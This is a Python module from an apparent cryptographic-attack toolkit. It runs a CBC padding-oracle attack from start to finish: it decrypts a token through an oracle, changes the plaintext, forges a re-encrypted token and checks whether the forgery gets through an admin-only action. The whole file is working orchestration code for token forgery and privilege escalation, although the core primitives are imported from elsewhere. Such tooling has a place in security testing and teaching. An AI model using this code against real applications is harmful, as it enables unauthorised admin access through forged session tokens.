"""Run a complete CBC padding-oracle attempt and classify its outcome.

The runner connects the decrypt/forge primitives to the project's shared
:class:`~modecrypt.attacks.base.AttackResult`. The application-specific parts
are supplied as callbacks: one changes the recovered plaintext, and one checks
whether the forged token is accepted for the admin-only action.
"""

from __future__ import annotations

from collections.abc import Callable
from dataclasses import dataclass

from modecrypt.attacks.base import AttackResult
from modecrypt.attacks.cbc.padding_oracle import PaddingOracleAttack


@dataclass(frozen=True)
class CbcAttackPlan:
    """Application-specific steps for one CBC objective."""

    objective: str
    transform: Callable[[bytes], bytes]
    verify: Callable[[bytes], bool | None]


def run_cbc_attack(
    token: bytes,
    oracle: Callable[[bytes], bool],
    plan: CbcAttackPlan,
    *,
    delay: float = 0.0,
    workers: int = 1,
) -> AttackResult:
    """Decrypt, modify, re-encrypt, and verify one CBC token.

    ``verify`` receives the forged token and must return ``True`` when the
    admin-only action succeeded, ``False`` when it was denied, and ``None`` when
    the result could not be determined.
    """
    attack = PaddingOracleAttack(oracle, delay=delay, workers=workers)
    plaintext = attack.decrypt_token(token, unpad=True)
    modified = plan.transform(plaintext)

    if not isinstance(modified, (bytes, bytearray)):
        raise TypeError("transform must return bytes")
    modified = bytes(modified)

    if modified == plaintext:
        return AttackResult(
            mode="CBC",
            objective=plan.objective,
            status="UNVERIFIED",
            evidence=(
                f"recovered {len(plaintext)} plaintext bytes",
                "transform did not change the plaintext",
            ),
        )

    forged = attack.encrypt_token(modified, pad=True)
    verified = plan.verify(forged)

    if verified is True:
        status = "SUCCESS"
    elif verified is False:
        status = "FAILED"
    else:
        status = "UNVERIFIED"

    return AttackResult(
        mode="CBC",
        objective=plan.objective,
        status=status,
        evidence=(
            f"recovered {len(plaintext)} plaintext bytes",
            f"forged a {len(forged)}-byte token",
            f"used {attack.probes} oracle queries",
            f"admin check returned {verified!r}",
        ),
    )
